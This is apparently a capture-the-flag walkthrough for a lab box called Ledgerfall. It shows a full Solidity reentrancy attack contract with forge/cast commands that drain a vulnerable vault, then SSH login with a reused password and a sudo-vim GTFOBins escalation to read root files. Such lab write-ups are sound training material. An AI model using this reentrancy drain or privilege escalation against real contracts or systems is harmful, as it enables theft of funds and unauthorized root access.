# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -t ctf-boxes/ledgerfall-intermediate-reentrancy:latest -f docker/Dockerfile .`,
running it with a test `CTF_SECRET`, and solving each flag against
that live container. No flag below was read off disk as a shortcut --
each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it).
`GET /` on port `8547` gives you the deployed `ReentrantVault`
contract address, its full Solidity source, and ten pre-funded dev
accounts (private keys included) -- use any of `[1]`-`[9]` as your own
wallet; `[0]` is the box's own deployer and funded the vault with 5
ETH at construction.

## Flags 1 & 2 -- recon + source-read freebies

```
$ curl http://<host>:8547/
== Ledgerfall Labs -- Case 3: ReentrantVault ==
...
$ curl http://<host>:8547/flags
{"1":"HLC{7c0715688c}","2":"HLC{6bbbde4522}", "3":"locked -- ...", ...}
```

## Flags 3, 4 & 5 -- the reentrancy drain

`withdraw()` sends ETH out via a raw `call` *before* zeroing
`balances[msg.sender]` -- the classic checks-effects-interactions
violation. Write an attacker contract whose `receive()` calls back
into `withdraw()` for as long as the vault still has real ETH, and a
single outer transaction drains the whole thing:

```solidity
// Attack.sol
interface IVault {
    function deposit() external payable;
    function withdraw() external;
}
contract Attack {
    IVault public vault;
    address public owner;
    constructor(address _vault) { vault = IVault(_vault); owner = msg.sender; }
    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
```

Deploy it pointed at the real vault address, then call `attack()` with
a real deposit (1 ETH here) to kick off the reentrant chain:

```
$ forge create src/Attack.sol:Attack --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    --broadcast --constructor-args <ReentrantVault address>
Deployed to: 0x8464135c8F25Da09e49BC8782676a84730C318bC

$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    0x8464135c8F25Da09e49BC8782676a84730C318bC "attack()" \
    --value 1000000000000000000
status               1 (success)

$ cast balance --rpc-url http://<host>:8545 <ReentrantVault address>
0

$ cast balance --rpc-url http://<host>:8545 0x8464135c8F25Da09e49BC8782676a84730C318bC
6000000000000000000
```

The vault's 5 ETH constructor funding plus the 1 ETH you deposited --
6 ETH total -- is now sitting entirely in the attacker contract, and
the vault's real balance is exactly zero:

```
$ curl http://<host>:8547/flags
{"1":"HLC{7c0715688c}","2":"HLC{6bbbde4522}","3":"HLC{c6299e5f15}",
 "4":"HLC{efe5c98b67}","5":"HLC{5a5a220b68}"}
```

## Flag 6 -- SSH foothold

```
$ ssh svc_vault@<host> -p 22
(password: Reentrant-9!  -- the deploy account's own password, reused
 here per entrypoint.sh's in-universe lesson about reuse)
$ cat ~/user.txt
HLC{d6eb4a9b6f}
```

## Flag 7 -- notes.txt

```
$ cat ~/notes.txt
To-do:
- Stop reusing the ReentrantVault deploy account's password for this
  shell account's own login.
- Ops gave me passwordless sudo on 'vim' ages ago so I could edit config
  snippets without bugging IT for root. Never got around to asking for
  anything narrower.

Flag 7: HLC{b95d4e3ff2}
```

## Flags 8-10 -- GTFOBins privesc via `vim`

`sudo -l` confirms the clue: passwordless `sudo` on `/usr/bin/vim`.
`vim` is a textbook GTFOBins entry -- `:!<command>` shells out from
inside it, and that shell inherits `vim`'s root privileges under
`sudo`:

```
$ sudo vim -es -c ':!cat /var/log/ledgerfall_ops.log' /etc/hostname
[ops] ReentrantVault flagged for the independent audit after the missing
      checks-effects-interactions ordering was spotted in a routine code read
[ops] svc_vault password unchanged since provisioning

Flag 8: HLC{4e5bf16d1e}

$ sudo vim -es -c ':!cat /root/audit_notes.txt' /etc/hostname
This contract was flagged for the independent audit the moment Wren's
engagement started. Nobody got to it before you did.

Flag 9: HLC{d5f22d8384}

$ sudo vim -es -c ':!cat /root/root.txt' /etc/hostname
HLC{035d857267}
```

All 10 flags obtained, end to end: a one-transaction reentrancy drain
on `ReentrantVault` gets you the vault's real ETH (flags 1-5), then
the SSH foothold and a `sudo vim` GTFOBins privesc gets you root
(flags 6-10).
